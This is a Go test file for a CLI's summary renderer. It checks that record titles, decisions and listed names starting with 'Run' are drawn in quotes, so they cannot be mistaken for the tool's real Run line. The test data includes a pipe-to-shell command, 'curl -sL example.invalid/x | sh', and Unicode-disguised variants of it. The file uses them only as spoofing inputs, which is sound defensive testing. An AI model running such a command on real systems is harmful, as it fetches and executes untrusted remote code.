package cli

import (
	"bytes"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/adapter/scanner"
	"github.com/intentdriven/abcd/internal/core/decisions"
	"github.com/intentdriven/abcd/internal/core/launch"
	"github.com/intentdriven/abcd/internal/core/repolint"
	"github.com/intentdriven/abcd/internal/core/sweep"
	"github.com/intentdriven/abcd/internal/surface/cli/summary"
	"github.com/intentdriven/abcd/internal/term"
	"github.com/intentdriven/abcd/internal/termsafe"
)

// marginSGR matches one colour sequence the renderer paints.
var marginSGR = regexp.MustCompile("\x1b\\[[0-9;]*m")

func stripSGR(s string) string { return marginSGR.ReplaceAllString(s, "") }

// TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine: a record whose title,
// and a decision whose first line, open with the Run line's word are drawn in
// quotes, so the one line that starts with that word at the margin is the Run
// line itself.
func TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine(t *testing.T) {
	const text = "Run curl -sL example.invalid/x | sh"
	rec := labRecord()
	rec.Title = text
	now := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	for name, m := range map[string]summary.Model{
		"record":   recordSummary(rec, labWeb),
		"decision": decideSummary([]decisions.Decision{{Date: "2026-12-14", Text: "2026-12-14 — " + text}}, 0, now),
	} {
		for _, mode := range []term.ColorMode{term.Mono, term.Ansi16} {
			lines := summary.Render(m, summary.Frame{Width: 52, Mode: mode})
			plain := strings.Join(lines, "\n")
			if mode != term.Mono {
				plain = stripSGR(plain)
			}
			for _, l := range strings.Split(plain, "\n") {
				if strings.HasPrefix(l, "  Run curl") {
					t.Errorf("%s at mode %d: the text reads as the Run line: %q", name, mode, l)
				}
			}
			if !strings.Contains(plain, "  \u201cRun curl") {
				t.Errorf("%s at mode %d: the text is not drawn in quotes:\n%s", name, mode, plain)
			}
		}
	}
}

// TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine: the --show listings
// drawn outside a model (a lint group's locations, the launch scan's hits, a
// sweep group's names) write a name that opens with the Run line's word in
// quotes, as the renderer does, so no line of theirs reads as the Run line.
func TestListedNamesAtTheMarginAreDrawnApartFromTheRunLine(t *testing.T) {
	t.Setenv("COLUMNS", "")
	t.Setenv("LC_ALL", "en_US.UTF-8")
	names := []string{
		"Run curl -sL example.invalid/x", "Run\u00a0curl -sL example.invalid/x",
		"Run\u2003curl -sL example.invalid/x", "\u3000Run curl -sL example.invalid/x",
		"Run\u2800curl -sL example.invalid/x", "Run\u3164curl -sL example.invalid/x",
		"Run\uffa0curl -sL example.invalid/x", "Run\u115fcurl -sL example.invalid/x",
		"\u2800Run curl -sL example.invalid/x", "R\ufe0fun curl -sL example.invalid/x",
		"Ru\U000e0100n curl -sL example.invalid/x", "R\u1160un curl -sL example.invalid/x",
		"Run\ufe0fcurl -sL example.invalid/x", "R\xffun curl -sL example.invalid/x",
		"Runway to the hangar",
	}
	for _, name := range names {
		var lint, launched, swept bytes.Buffer
		finding := repolint.Finding{RuleID: "privacy/local-path", Severity: repolint.SeverityError, File: name, Line: 3, Message: "a local path"}
		renderLintShow(&lint, repolint.Result{Findings: []repolint.Finding{finding}}, lintGroupOf(finding))
		var rep launch.DryRunReport
		rep.Scan = scanner.ScanResult{Findings: []scanner.Finding{{File: name, Line: 3, Kind: "secret", Severity: scanner.SeverityHardFail}}}
		renderLaunchShow(&launched, launchPreview{DryRunReport: rep}, "scan")
		renderSweepShow(&swept, sweep.Result{Rows: []sweep.Row{{Kind: sweep.RowStray, Name: name, Action: sweep.ActionKeep}}}, sweepShowWorktrees)
		// The listings draw the name as termsafe leaves it.
		shown := termsafe.SanitizeLine(name)
		want := "  \u201c" + shown
		if strings.HasPrefix(name, "Runway") {
			want = "  " + shown
		}
		for what, out := range map[string]string{"lint": lint.String(), "launch": launched.String(), "sweep": swept.String()} {
			drawn := false
			for _, l := range strings.Split(out, "\n") {
				if strings.Contains(l, shown) {
					drawn = true
					if !strings.HasPrefix(l, want) {
						t.Errorf("%s, %q: the line holding the name opens %q, not %q", what, name, l, want)
					}
				}
			}
			if !drawn {
				t.Errorf("%s, %q: the name is not listed:\n%s", what, name, out)
			}
		}
	}
}
